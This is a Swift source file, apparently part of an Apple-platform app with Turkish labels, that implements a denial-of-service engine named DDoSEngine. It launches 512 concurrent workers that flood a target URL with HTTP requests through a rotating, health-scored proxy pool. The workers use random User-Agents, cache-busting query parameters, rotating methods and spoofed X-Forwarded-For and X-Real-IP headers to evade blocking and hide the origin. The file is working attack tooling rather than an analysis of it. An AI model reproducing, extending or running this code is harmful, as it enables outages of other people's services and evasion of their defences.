// Sources/Proxy/DDoSCore.swift
import Foundation
import Combine

// MARK: - Proxy

enum ProxyScheme: String { case http, https, socks5 }

struct ProxyConfig: Identifiable, Hashable {
    let id: String
    var scheme: ProxyScheme
    var host: String
    var port: Int
    var username: String?
    var password: String?

    init(scheme: ProxyScheme, host: String, port: Int,
         username: String? = nil, password: String? = nil) {
        self.scheme = scheme; self.host = host; self.port = port
        self.username = username; self.password = password
        var raw = "\(scheme.rawValue)://"
        if let u = username, let p = password { raw += "\(u):\(p)@" }
        if host.contains(":") { raw += "[\(host)]:\(port)" } else { raw += "\(host):\(port)" }
        self.id = raw
    }
    var display: String { id }

    var connectionProxyDictionary: [AnyHashable: Any]? {
        let h = host.contains(":") ? "[\(host)]" : host
        switch scheme {
        case .http, .https:
            var d: [AnyHashable: Any] = [
                "HTTPEnable": 1, "HTTPProxy": h, "HTTPPort": port,
                "HTTPSEnable": 1, "HTTPSProxy": h, "HTTPSPort": port
            ]
            if let u = username, let p = password {
                d["HTTPProxyUsername"] = u; d["HTTPProxyPassword"] = p
                d["HTTPSProxyUsername"] = u; d["HTTPSProxyPassword"] = p
            }
            return d
        case .socks5:
            return ["SOCKSEnable": 1, "SOCKSProxy": h, "SOCKSPort": port, "SOCKSVersion": 5]
        }
    }
}

enum ProxyParser {
    static func parse(_ raw: String) -> ProxyConfig? {
        let line = raw.trimmingCharacters(in: .whitespacesAndNewlines)
        guard !line.isEmpty, !line.hasPrefix("#") else { return nil }
        var scheme: ProxyScheme = .http
        var rest = line
        if let r = line.range(of: "://") {
            scheme = ProxyScheme(rawValue: String(line[line.startIndex..<r.lowerBound]).lowercased()) ?? .http
            rest = String(line[r.upperBound...])
        }
        var user: String?; var pass: String?
        if let at = rest.lastIndex(of: "@") {
            let creds = String(rest[rest.startIndex..<at])
            rest = String(rest[rest.index(after: at)...])
            if let c = creds.firstIndex(of: ":") {
                user = String(creds[creds.startIndex..<c])
                pass = String(creds[creds.index(after: c)...])
            } else { user = creds }
        }
        let hp: (String, Int)?
        if rest.hasPrefix("[") {
            guard let close = rest.firstIndex(of: "]") else { return nil }
            let host = String(rest[rest.index(after: rest.startIndex)..<close])
            let after = rest[rest.index(after: close)...]
            guard after.hasPrefix(":"),
                  let port = Int(after.dropFirst()), (1...65535).contains(port),
                  !host.isEmpty else { return nil }
            hp = (host, port)
        } else {
            let parts = rest.split(separator: ":", omittingEmptySubsequences: false)
            if parts.count == 2, let p = Int(parts[1]), (1...65535).contains(p), !parts[0].isEmpty {
                hp = (String(parts[0]), p)
            } else if parts.count > 2, let p = Int(parts.last!), (1...65535).contains(p) {
                let h = parts.dropLast().joined(separator: ":")
                guard !h.isEmpty else { return nil }
                hp = (h, p)
            } else { return nil }
        }
        guard let (h, p) = hp else { return nil }
        return ProxyConfig(scheme: scheme, host: h, port: p, username: user, password: pass)
    }

    static func parseMany(_ text: String) -> [ProxyConfig] {
        var seen = Set<String>(); var out: [ProxyConfig] = []
        for l in text.split(whereSeparator: { $0 == "\n" || $0 == "\r" || $0 == "," || $0 == ";" }) {
            guard let p = parse(String(l)) else { continue }
            if seen.insert(p.id).inserted { out.append(p) }
        }
        return out
    }
}

// MARK: - Proxy health + pool

struct ProxyHealth {
    var attempts: Int = 0
    var successes: Int = 0
    var latEWMA: Double = 0
    var okEWMA: Double = 0.5
    var consecutiveFails: Int = 0
    var cooldownUntil: Date = .distantPast
    var score: Double {
        let base = max(0.05, min(1.0, okEWMA))
        let lat = latEWMA > 0 ? max(0.25, 1.0 - min(1.0, latEWMA / 4000.0)) : 1.0
        return base * lat
    }
}

final class ProxyPool {
    private let lock = NSLock()
    private var proxies: [ProxyConfig] = []
    private var health: [String: ProxyHealth] = [:]

    func set(_ list: [ProxyConfig]) {
        lock.lock()
        proxies = list
        let ids = Set(list.map { $0.id })
        health = health.filter { ids.contains($0.key) }
        for p in list where health[p.id] == nil { health[p.id] = ProxyHealth() }
        lock.unlock()
    }
    func clear() { lock.lock(); proxies = []; health = [:]; lock.unlock() }
    var count: Int { lock.lock(); let c = proxies.count; lock.unlock(); return c }
    var cooling: Int {
        lock.lock(); let n = Date()
        let c = health.values.filter { $0.cooldownUntil > n }.count
        lock.unlock(); return c
    }
    func allHealth() -> [(ProxyConfig, ProxyHealth)] {
        lock.lock(); defer { lock.unlock() }
        return proxies.compactMap { p in health[p.id].map { (p, $0) } }
    }

    func next() -> ProxyConfig? {
        lock.lock(); defer { lock.unlock() }
        guard !proxies.isEmpty else { return nil }
        let now = Date()
        var total = 0.0
        var cands: [(ProxyConfig, Double)] = []
        for p in proxies {
            let h = health[p.id] ?? ProxyHealth()
            if h.cooldownUntil > now { continue }
            let w = h.score
            if w <= 0 { continue }
            cands.append((p, w)); total += w
        }
        guard !cands.isEmpty, total > 0 else { return nil }
        var r = Double.random(in: 0..<total)
        for (p, w) in cands { r -= w; if r <= 0 { return p } }
        return cands.last?.0
    }

    func reportSuccess(_ p: ProxyConfig, latencyMs: Int) {
        lock.lock(); defer { lock.unlock() }
        var h = health[p.id] ?? ProxyHealth()
        h.attempts += 1; h.successes += 1
        h.consecutiveFails = 0
        h.okEWMA = h.okEWMA * 0.75 + 0.25
        let v = Double(max(0, latencyMs))
        h.latEWMA = h.latEWMA == 0 ? v : h.latEWMA * 0.7 + v * 0.3
        health[p.id] = h
    }

    func reportFailure(_ p: ProxyConfig, hard: Bool) {
        lock.lock(); defer { lock.unlock() }
        var h = health[p.id] ?? ProxyHealth()
        h.attempts += 1; h.consecutiveFails += 1
        h.okEWMA = h.okEWMA * 0.75
        if hard || h.consecutiveFails >= 3 {
            let cd = min(60.0, Double(5 * h.consecutiveFails))
            h.cooldownUntil = Date().addingTimeInterval(cd)
        }
        health[p.id] = h
    }
}

// MARK: - Store

@MainActor
final class ProxyStore: ObservableObject {
    @Published private(set) var count: Int = 0
    @Published private(set) var cooldownCount: Int = 0
    @Published private(set) var healthList: [(ProxyConfig, ProxyHealth)] = []
    @Published var rawText: String = "" {
        didSet { UserDefaults.standard.set(rawText, forKey: Self.key) }
    }
    private static let key = "proxy.list.raw"
    let pool = ProxyPool()
    private var timer: Timer?

    init() {
        rawText = UserDefaults.standard.string(forKey: Self.key) ?? ""
        reload()
        timer = Timer.scheduledTimer(withTimeInterval: 3, repeats: true) { [weak self] _ in
            Task { @MainActor in self?.refresh() }
        }
    }
    deinit { timer?.invalidate() }

    func reload() { pool.set(ProxyParser.parseMany(rawText)); refresh() }
    func clear() { rawText = ""; pool.clear(); refresh() }

    func refresh() {
        count = pool.count
        cooldownCount = pool.cooling
        healthList = pool.allHealth()
    }
}

// MARK: - Profiles

enum AttackProfile: String, CaseIterable, Identifiable {
    case browser = "Tarayıcı"
    case mobile = "Mobil"
    case api = "API"
    case aggressive = "Agresif"
    case custom = "Özel"
    var id: String { rawValue }

    func headers() -> [String: String] {
        switch self {
        case .browser:
            return [
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
                "Accept-Language": "tr-TR,tr;q=0.9,en;q=0.8",
                "Accept-Encoding": "gzip, deflate, br",
                "Cache-Control": "no-cache",
                "Pragma": "no-cache",
                "Sec-Fetch-Dest": "document", "Sec-Fetch-Mode": "navigate",
                "Sec-Fetch-Site": "none", "Upgrade-Insecure-Requests": "1"
            ]
        case .mobile:
            return [
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Accept-Language": "tr-TR,tr;q=0.9",
                "Accept-Encoding": "gzip, deflate, br",
                "Cache-Control": "no-cache"
            ]
        case .api:
            return [
                "Accept": "application/json, text/plain, */*",
                "Accept-Language": "en-US,en;q=0.9",
                "Content-Type": "application/json"
            ]
        case .aggressive:
            return ["Accept": "*/*", "Accept-Encoding": "identity", "Cache-Control": "no-store"]
        case .custom: return [:]
        }
    }
}

// MARK: - Utilities

final class LatencyWindow {
    private let lock = NSLock()
    private var buf: [Int] = []
    private let cap: Int
    init(cap: Int = 1000) { self.cap = cap }
    func add(_ v: Int) {
        guard v >= 0 else { return }
        lock.lock(); defer { lock.unlock() }
        buf.append(v); if buf.count > cap { buf.removeFirst(buf.count - cap) }
    }
    func snapshot() -> (p50: Int, p95: Int, p99: Int, avg: Double) {
        lock.lock(); let arr = buf; lock.unlock()
        guard !arr.isEmpty else { return (0, 0, 0, 0) }
        let s = arr.sorted(); let n = s.count
        func pct(_ p: Double) -> Int { s[min(n - 1, Int(Double(n) * p))] }
        return (pct(0.50), pct(0.95), pct(0.99), Double(s.reduce(0, +)) / Double(n))
    }
    func clear() { lock.lock(); buf.removeAll(); lock.unlock() }
}

final class ConcurrencyLimiter {
    private let lock = NSLock()
    private var active = 0
    private var target: Int
    private let maxTarget: Int
    private var inc = 0, dec = 0

    init(initial: Int, max: Int = 512) {
        target = max(1, min(initial, max)); maxTarget = max(1, max)
    }
    func tryAcquire() -> Bool {
        lock.lock(); defer { lock.unlock() }
        guard active < target else { return false }
        active += 1; return true
    }
    func release() { lock.lock(); active -= 1; lock.unlock() }
    func report(success: Bool) {
        lock.lock(); defer { lock.unlock() }
        if success {
            inc += 1; dec = 0
            if inc >= 20, target < maxTarget {
                target = min(maxTarget, target + max(1, target / 4)); inc = 0
            }
        } else {
            dec += 1; inc = 0
            if dec >= 5, target > 1 { target = max(1, target / 2); dec = 0 }
        }
    }
    var current: Int { lock.lock(); let v = target; lock.unlock(); return v }
}

final class TokenBucket {
    private let lock = NSLock()
    private var tokens: Double
    private var last: Date
    private var rate: Double
    private let burst: Double
    init(rate: Double) {
        self.rate = max(0.1, rate)
        self.burst = max(1, rate)
        self.tokens = self.burst
        self.last = Date()
    }
    private func refill() {
        let now = Date(); let dt = now.timeIntervalSince(last); last = now
        tokens = min(burst, tokens + dt * rate)
    }
    func tryTake() -> Bool {
        lock.lock(); defer { lock.unlock() }
        refill()
        if tokens >= 1 { tokens -= 1; return true }
        return false
    }
    func waitTime() -> TimeInterval {
        lock.lock(); defer { lock.unlock() }
        refill()
        return tokens >= 1 ? 0 : (1 - tokens) / rate
    }
}

final class LogRing {
    private let lock = NSLock()
    private var buf: [LogEntry] = []
    private let cap: Int
    init(cap: Int = 300) { self.cap = cap }
    func append(_ e: LogEntry) {
        lock.lock(); defer { lock.unlock() }
        buf.append(e); if buf.count > cap { buf.removeFirst(buf.count - cap) }
    }
    func snapshot() -> [LogEntry] { lock.lock(); let s = buf; lock.unlock(); return s }
    func clear() { lock.lock(); buf.removeAll(); lock.unlock() }
}

enum RandomUA {
    static let pool = [
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_0) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
        "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Mobile Safari/537.36",
        "curl/8.6.0", "python-requests/2.31.0",
        "Mozilla/5.0 (X11; Linux x86_64; rv:124.0) Gecko/20100101 Firefox/124.0"
    ]
    static func next() -> String { pool.randomElement() ?? pool[0] }
}

enum RandomIPS {
    static func next() -> String {
        "\(Int.random(in: 1...223)).\(Int.random(in: 0...255)).\(Int.random(in: 0...255)).\(Int.random(in: 1...254))"
    }
}

final class SessionCache {
    private let lock = NSLock()
    private var cache: [String: URLSession] = [:]
    private var order: [String] = []
    private let cap: Int
    init(cap: Int = 64) { self.cap = cap }
    func session(for key: String, build: () -> URLSession) -> URLSession {
        lock.lock()
        if let s = cache[key] {
            if let i = order.firstIndex(of: key) { order.remove(at: i); order.append(key) }
            lock.unlock(); return s
        }
        lock.unlock()
        let s = build()
        lock.lock()
        if let ex = cache[key] { lock.unlock(); s.invalidateAndCancel(); return ex }
        cache[key] = s; order.append(key)
        var evicted: URLSession?
        if order.count > cap {
            let old = order.removeFirst()
            evicted = cache.removeValue(forKey: old)
        }
        lock.unlock()
        evicted?.invalidateAndCancel()
        return s
    }
    func invalidateAll() {
        lock.lock()
        let all = Array(cache.values); cache.removeAll(); order.removeAll()
        lock.unlock()
        all.forEach { $0.invalidateAndCancel() }
    }
}

// MARK: - Stats / Log

struct DDoSStats: Equatable {
    var sent = 0, success = 0, failed = 0, bytes = 0
    var rps: Double = 0, avgLatencyMs: Double = 0
    var p50 = 0, p95 = 0, p99 = 0, currentConcurrency = 0
    var startedAt = Date()
}

enum DDoSErrorKind: String, Hashable {
    case timeout, dns, refused, tls, proxy, cancelled, http4xx, http5xx, other
}

struct LogEntry: Identifiable, Hashable {
    let id = UUID()
    let ts: Date
    let method: String
    let path: String
    let proxy: String
    let status: Int
    let ms: Int
    let bytes: Int
    let error: String?
}

// MARK: - Attack Context (nonisolated, thread-safe)

final class AttackContext {
    let limiter: ConcurrencyLimiter
    let bucket: TokenBucket?
    let sessionCache: SessionCache
    let pool: ProxyPool
    let baseConfig: URLSessionConfiguration
    let baseComponents: URLComponents
    let host: String
    let paths: [String]
    let rotateMethods: [String]
    let randomizeHeaders: Bool
    let randomizePath: Bool
    let useAdaptive: Bool
    let autoStopThreshold: Int
    let deadline: Date
    let bodyPad: Int
    let logRing: LogRing
    let latency: LatencyWindow
    private let cLock = NSLock()
    private var sentC = 0, okC = 0, failC = 0, bytesC = 0
    private var consecutive = 0
    private var errorsC: [DDoSErrorKind: Int] = [:]
    private var stopFlag = false
    private let onStop: @Sendable () -> Void

    init(limiter: ConcurrencyLimiter, bucket: TokenBucket?,
         sessionCache: SessionCache, pool: ProxyPool,
         baseConfig: URLSessionConfiguration, baseComponents: URLComponents,
         host: String, paths: [String], rotateMethods: [String],
         randomizeHeaders: Bool, randomizePath: Bool, useAdaptive: Bool,
         autoStopThreshold: Int, deadline: Date, bodyPad: Int,
         logRing: LogRing, latency: LatencyWindow,
         onStop: @escaping @Sendable () -> Void) {
        self.limiter = limiter; self.bucket = bucket
        self.sessionCache = sessionCache; self.pool = pool
        self.baseConfig = baseConfig; self.baseComponents = baseComponents
        self.host = host; self.paths = paths; self.rotateMethods = rotateMethods
        self.randomizeHeaders = randomizeHeaders; self.randomizePath = randomizePath
        self.useAdaptive = useAdaptive; self.autoStopThreshold = autoStopThreshold
        self.deadline = deadline; self.bodyPad = bodyPad
        self.logRing = logRing; self.latency = latency; self.onStop = onStop
    }

    func markStop() { cLock.lock(); stopFlag = true; cLock.unlock() }

    func snapshot() -> (sent: Int, ok: Int, fail: Int, bytes: Int, errors: [DDoSErrorKind: Int]) {
        cLock.lock(); defer { cLock.unlock() }
        return (sentC, okC, failC, bytesC, errorsC)
    }

    func record(_ log: LogEntry, ok: Bool, bytes: Int, ms: Int, err: DDoSErrorKind?) {
        cLock.lock()
        let skip = stopFlag
        var triggerStop = false
        if !skip {
            sentC += 1
            if ok { okC += 1; consecutive = 0 }
            else {
                failC += 1; consecutive += 1
                if autoStopThreshold > 0, consecutive >= autoStopThreshold { triggerStop = true }
            }
            bytesC += bytes
            if let err { errorsC[err, default: 0] += 1 }
        }
        cLock.unlock()
        latency.add(ms)
        if !skip { logRing.append(log) }
        if triggerStop { onStop() }
    }
}

// MARK: - Engine

@MainActor
final class DDoSEngine: ObservableObject {
    @Published private(set) var stats = DDoSStats()
    @Published private(set) var running = false
    @Published private(set) var errors: [DDoSErrorKind: Int] = [:]
    @Published private(set) var logs: [LogEntry] = []

    private var workers: [Task<Void, Never>] = []
    private var ticker: Task<Void, Never>?
    private weak var store: ProxyStore?
    private var ctx: AttackContext?
    private var logRing = LogRing(cap: 300)
    private var latency = LatencyWindow(cap: 1000)
    private var publishLogs = false

    func attach(store: ProxyStore) { self.store = store }
    func setPublishLogs(_ v: Bool) { publishLogs = v; if v { logs = logRing.snapshot() } }
    func clearLogs() { logRing.clear(); logs = [] }

    struct Options {
        var url: URL
        var method: String
        var headers: [String: String]
        var body: Data?
        var concurrency: Int
        var duration: TimeInterval
        var randomizePath: Bool
        var adaptiveConcurrency: Bool
        var rateLimitRPS: Double
        var autoStopAfterFailures: Int
        var rotateMethods: [String]
        var randomizeHeaderValues: Bool
        var pathWordlist: [String]
    }

    func start(options o: Options) {
        guard !running else { return }
        guard let scheme = o.url.scheme?.lowercased(),
              scheme == "http" || scheme == "https",
              let host = o.url.host, !host.isEmpty else { return }
        if let b = o.body, b.count > 1_048_576 { return }

        running = true
        logs = []; logRing.clear(); latency.clear(); errors = [:]
        stats = DDoSStats(startedAt: Date())

        let limiter = ConcurrencyLimiter(initial: o.concurrency, max: 512)
        let bucket = o.rateLimitRPS > 0 ? TokenBucket(rate: o.rateLimitRPS) : nil
        let sc = SessionCache(cap: 64)
        let deadline = Date().addingTimeInterval(min(max(o.duration, 1), 3600))

        let cfg = URLSessionConfiguration.ephemeral
        cfg.timeoutIntervalForRequest = 12
        cfg.timeoutIntervalForResource = 20
        cfg.requestCachePolicy = .reloadIgnoringLocalCacheData
        cfg.httpShouldSetCookies = false
        cfg.httpCookieAcceptPolicy = .never
        cfg.waitsForConnectivity = false
        cfg.httpMaximumConnectionsPerHost = 64
        cfg.httpAdditionalHeaders = o.headers

        var baseComps = URLComponents(url: o.url, resolvingAgainstBaseURL: false) ?? URLComponents()
        if baseComps.path.isEmpty { baseComps.path = "/" }

        let pool = store?.pool ?? ProxyPool()
        let paths = o.pathWordlist.isEmpty ? ["/"] : o.pathWordlist
        let rMethods = o.rotateMethods.map { $0.uppercased() }

        let ctxRef = AtomicBox<AttackContext?>(nil)
        let ctx = AttackContext(
            limiter: limiter, bucket: bucket, sessionCache: sc, pool: pool,
            baseConfig: cfg, baseComponents: baseComps, host: host,
            paths: paths, rotateMethods: rMethods,
            randomizeHeaders: o.randomizeHeaderValues, randomizePath: o.randomizePath,
            useAdaptive: o.adaptiveConcurrency, autoStopThreshold: o.autoStopAfterFailures,
            deadline: deadline, bodyPad: 0,
            logRing: logRing, latency: latency,
            onStop: { [weak self] in
                Task { @MainActor in self?.finish() }
            })
        ctxRef.value = ctx
        self.ctx = ctx

        let method = o.method.uppercased()
        let allowBody = !(method == "GET" || method == "HEAD")
        let bodyData = allowBody ? o.body : nil
        let headers = o.headers
        let url = o.url

        for _ in 0..<512 {
            let t = Task.detached(priority: .high) { [ctx] in
                await DDoSEngine.workerLoop(ctx: ctx, url: url,
                                            method: method,
                                            headers: headers, body: bodyData)
            }
            workers.append(t)
        }

        ticker = Task { [weak self] in
            guard let self else { return }
            while Date() < deadline {
                try? await Task.sleep(nanoseconds: 500_000_000)
                if Task.isCancelled { break }
                await MainActor.run { self.tick() }
                let alive = await self.running
                if !alive { break }
            }
            await MainActor.run { self.finish() }
        }
    }

    func stop() { finish() }

    private func finish() {
        guard running else { return }
        running = false
        ctx?.markStop()
        workers.forEach { $0.cancel() }
        workers.removeAll()
        ticker?.cancel(); ticker = nil
        tick()
    }

    private func tick() {
        guard let ctx else { return }
        let snap = ctx.snapshot()
        let elapsed = max(0.001, Date().timeIntervalSince(stats.startedAt))
        let pct = latency.snapshot()
        var n = stats
        n.sent = snap.sent; n.success = snap.ok; n.failed = snap.fail; n.bytes = snap.bytes
        n.rps = Double(snap.sent) / elapsed
        n.p50 = pct.p50; n.p95 = pct.p95; n.p99 = pct.p99
        n.avgLatencyMs = pct.avg
        n.currentConcurrency = ctx.limiter.current
        stats = n
        errors = snap.errors
        if publishLogs { logs = logRing.snapshot() }
    }

    private nonisolated static func workerLoop(ctx: AttackContext,
                                               url: URL, method: String,
                                               headers: [String: String],
                                               body: Data?) async {
        while !Task.isCancelled && Date() < ctx.deadline {
            if let b = ctx.bucket {
                if !b.tryTake() {
                    try? await Task.sleep(nanoseconds: UInt64(max(0, b.waitTime()) * 1_000_000_000))
                    continue
                }
            }
            guard ctx.limiter.tryAcquire() else {
                try? await Task.sleep(nanoseconds: 15_000_000)
                continue
            }
            defer { ctx.limiter.release() }

            let proxy = ctx.pool.next()
            let key = proxy?.display ?? "direct"

            var req = URLRequest(url: url)
            let chosenMethod: String
            if !ctx.rotateMethods.isEmpty {
                chosenMethod = ctx.rotateMethods.randomElement() ?? method
            } else { chosenMethod = method }
            req.httpMethod = chosenMethod
            req.httpBody = body

            var h = headers
            h["User-Agent"] = h["User-Agent"] ?? RandomUA.next()
            if ctx.randomizeHeaders {
                h["X-Forwarded-For"] = RandomIPS.next()
                h["X-Real-IP"] = RandomIPS.next()
                h["X-Forwarded-Host"] = ctx.host
                h["Referer"] = "https://\(ctx.host)/"
            }
            for (k, v) in h { req.setValue(v, forHTTPHeaderField: k) }
            req.setValue("no-store", forHTTPHeaderField: "Cache-Control")

            var comps = ctx.baseComponents
            var modified = false
            if !ctx.paths.isEmpty, ctx.paths != ["/"], let rp = ctx.paths.randomElement() {
                comps.path = rp; modified = true
            }
            if ctx.randomizePath {
                var items = comps.queryItems ?? []
                items.append(URLQueryItem(name: "r", value: String(UUID().uuidString.prefix(10))))
                comps.queryItems = items; modified = true
            }
            if modified, let u = comps.url { req.url = u }

            let session = ctx.sessionCache.session(for: key) {
                let c = ctx.baseConfig.copy() as! URLSessionConfiguration
                if let proxy, let dict = proxy.connectionProxyDictionary {
                    c.connectionProxyDictionary = dict
                }
                return URLSession(configuration: c)
            }

            let t0 = Date()
            do {
                let (data, resp) = try await session.data(for: req)
                let ms = Int(Date().timeIntervalSince(t0) * 1000)
                let code = (resp as? HTTPURLResponse)?.statusCode ?? 0
                let ok = (200...399).contains(code)
                if ok {
                    if let proxy { ctx.pool.reportSuccess(proxy, latencyMs: ms) }
                    if ctx.useAdaptive { ctx.limiter.report(success: true) }
                    ctx.record(LogEntry(ts: Date(), method: chosenMethod,
                                        path: req.url?.path ?? "/",
                                        proxy: key, status: code, ms: ms,
                                        bytes: data.count, error: nil),
                               ok: true, bytes: data.count, ms: ms, err: nil)
                } else {
                    let kind: DDoSErrorKind = (400..<500).contains(code) ? .http4xx : .http5xx
                    if let proxy { ctx.pool.reportFailure(proxy, hard: code >= 500) }
                    if ctx.useAdaptive { ctx.limiter.report(success: false) }
                    ctx.record(LogEntry(ts: Date(), method: chosenMethod,
                                        path: req.url?.path ?? "/",
                                        proxy: key, status: code, ms: ms,
                                        bytes: data.count, error: kind.rawValue),
                               ok: false, bytes: data.count, ms: ms, err: kind)
                }
            } catch is CancellationError {
                return
            } catch {
                let ms = Int(Date().timeIntervalSince(t0) * 1000)
                let kind = classify(error)
                if let proxy {
                    let hard = (kind == .proxy || kind == .timeout || kind == .refused)
                    ctx.pool.reportFailure(proxy, hard: hard)
                }
                if ctx.useAdaptive { ctx.limiter.report(success: false) }
                ctx.record(LogEntry(ts: Date(), method: chosenMethod,
                                    path: req.url?.path ?? "/",
                                    proxy: key, status: 0, ms: ms,
                                    bytes: 0, error: kind.rawValue),
                           ok: false, bytes: 0, ms: -1, err: kind)
            }
        }
    }

    private nonisolated static func classify(_ e: Error) -> DDoSErrorKind {
        let ns = e as NSError
        if ns.domain == NSURLErrorDomain {
            switch ns.code {
            case NSURLErrorTimedOut: return .timeout
            case NSURLErrorCannotFindHost, NSURLErrorDNSLookupFailed: return .dns
            case NSURLErrorCannotConnectToHost, NSURLErrorNetworkConnectionLost: return .refused
            case NSURLErrorSecureConnectionFailed, NSURLErrorServerCertificateUntrusted: return .tls
            case NSURLErrorCancelled: return .cancelled
            default: return .other
            }
        }
        return .other
    }
}

final class AtomicBox<T> {
    private let lock = NSLock()
    private var _value: T
    init(_ v: T) { _value = v }
    var value: T {
        get { lock.lock(); let v = _value; lock.unlock(); return v }
        set { lock.lock(); _value = newValue; lock.unlock() }
    }
}
